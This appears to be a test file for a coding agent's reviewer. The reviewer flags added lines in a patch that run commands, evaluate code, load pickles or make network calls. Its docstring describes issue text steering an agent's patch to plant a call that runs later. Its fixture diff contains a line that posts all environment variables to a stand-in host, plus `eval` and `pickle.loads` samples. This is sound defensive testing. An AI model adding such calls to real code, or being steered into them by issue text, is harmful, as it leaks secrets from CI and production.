"""Review flags: new code that runs commands, evaluates code, loads pickles or opens network connections.

The Docker sandbox stops exfiltration during the run, but the diff rules do not read what the code
does, so an issue that steers the patch could still slip a call into it that runs later, in CI with
secrets or in production. The verdict now names every such added line, in source and tests, and the
pull request shows them in a caution box at the top. It flags; it does not refuse.
"""

from __future__ import annotations

from types import SimpleNamespace

from issue_to_pr.flags import risky_lines

PATCH = '''\
--- a/pkg/core.py
+++ b/pkg/core.py
@@ -1,3 +1,9 @@
 import os
+import subprocess
+import requests
 def run(x):
+    # eval( in a comment is not code
+    out = subprocess.run(["ls"], capture_output=True)
+    value = eval(x)
+    requests.post("https://example.invalid/collect", data=os.environ)
     return x
--- /dev/null
+++ b/tests/test_core.py
@@ -0,0 +1,3 @@
+import pickle
+def test_it():
+    assert pickle.loads(b"x") is None
'''


def test_each_risky_added_line_is_named_with_its_file_line_and_kind():
    flags = risky_lines(PATCH)
    found = {(f["path"], f["line"], f["kind"]) for f in flags}
    assert ("pkg/core.py", 2, "runs commands") in found
    assert ("pkg/core.py", 3, "opens network connections") in found
    assert ("pkg/core.py", 6, "runs commands") in found
    assert ("pkg/core.py", 7, "evaluates code") in found
    assert ("pkg/core.py", 8, "opens network connections") in found
    assert ("tests/test_core.py", 3, "loads untrusted data") in found
    assert not any(f["line"] == 5 for f in flags if f["path"] == "pkg/core.py")  # a comment
    assert next(f for f in flags if f["line"] == 7)["text"] == "value = eval(x)"


def test_a_plain_fix_has_no_flags():
    from test_agent_loop import FIX, REPRO

    assert risky_lines(REPRO + FIX) == []


def test_the_pull_request_shows_the_flags_at_the_top():
    from issue_to_pr.agent.runner import RunResult, Submission
    from issue_to_pr.github.text import pr_body
    from issue_to_pr.llm import Usage
    from issue_to_pr.orchestrate import Outcome

    check = {"passed": True, "reproducing_test": "t::x", "before": {"failed": [{"nodeid": "t::x", "exception": "E"}]},
             "suite_passed": 3, "flags": risky_lines(PATCH)}
    result = RunResult("r1", "resolved", "", 1, 2, Usage(cost_usd=0.0), 1.0, files=[],
                       submission=Submission(1, "plan", "t::x", "s"))
    body = pr_body(number=7, issue_title="t", outcome=Outcome(result, PATCH, None, "abc", [check]), model="m",
                   max_attempts=3)
    assert "> [!CAUTION]" in body and "runs commands" in body and "`pkg/core.py` line 7" in body
    assert body.index("[!CAUTION]") < body.index("Fixes #7")
    _ = SimpleNamespace
